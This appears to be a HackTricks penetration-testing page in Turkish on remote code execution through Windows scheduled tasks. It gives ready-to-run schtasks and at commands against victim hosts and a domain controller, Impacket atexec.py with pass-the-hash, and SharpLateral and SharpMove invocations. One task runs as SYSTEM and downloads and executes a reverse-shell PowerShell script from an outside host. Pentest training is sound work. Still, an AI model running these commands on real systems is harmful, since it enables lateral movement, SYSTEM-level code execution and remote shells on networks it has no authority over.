# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Nasıl çalışır?

Bir Windows ana bilgisayarında yönetici erişimine sahip bir operatör, zamanlanmış bir görevi uzaktan oluşturup başlatabilir. `/S` seçeneği uzak ana bilgisayarı belirtir; `/U` ve `/P`, gerektiğinde görevi oluşturmak için kimlik bilgilerini sağlar; `/RU` ise görevin hangi hesap altında çalışacağını seçer. `/TR` ile belirtilen komutun uzak sistemde bulunması gerekir.<sup>[[1]](#references)</sup>

Eski `at` komutu da Zamanlama hizmeti çalışırken uzak bir ana bilgisayarda komut zamanlayabilir. Zamanlanmış işleri hizmet hesabı altında yürütür; bu hesap genellikle `SYSTEM`'dir:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Önce görevi oluşturun, ardından başlatın:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Örneğin:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Haftalık yinelenen bir görev için geçerli bir haftalık zamanlama kullanın ve günü açıkça belirtin:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Bir görev eylemi PowerShell'i doğrudan da çağırabilir. Aşağıdaki laboratuvar örneği bir betik indirip çalıştırır; yükü yalnızca değerlendirme için yetkilendirilmiş altyapıda barındırın:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Impacket'in `atexec.py` aracı, Görev Zamanlayıcı hizmeti üzerinden uzaktan komut yürütmeyi otomatikleştirir ve parola, NTLM karması veya Kerberos kimlik doğrulamasını kabul eder.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` üzerinden SMB

Görev Zamanlayıcı üzerinden komutları çalıştırın (SMB üzerinden _\pipe\atsvc_ kullanarak).\
**Kali** 'de /usr/share/doc/python3-impacket/examples/ konumunda bulunur

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral ve SharpMove

SharpLateral, zamanlanmış görevlerle yürütme yöntemi sunar:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove, Görev Zamanlayıcı için başka bir uygulama sunar:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Silver ticket'larla schtasks kullanımı hakkında daha fazla bilgiye [**buradan ulaşabilirsiniz**](../active-directory-methodology/silver-ticket.md#host).

Test görevlerini kullandıktan sonra kaldırın:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Microsoft Learn - schtasks oluşturma](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn - `at` komutu](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
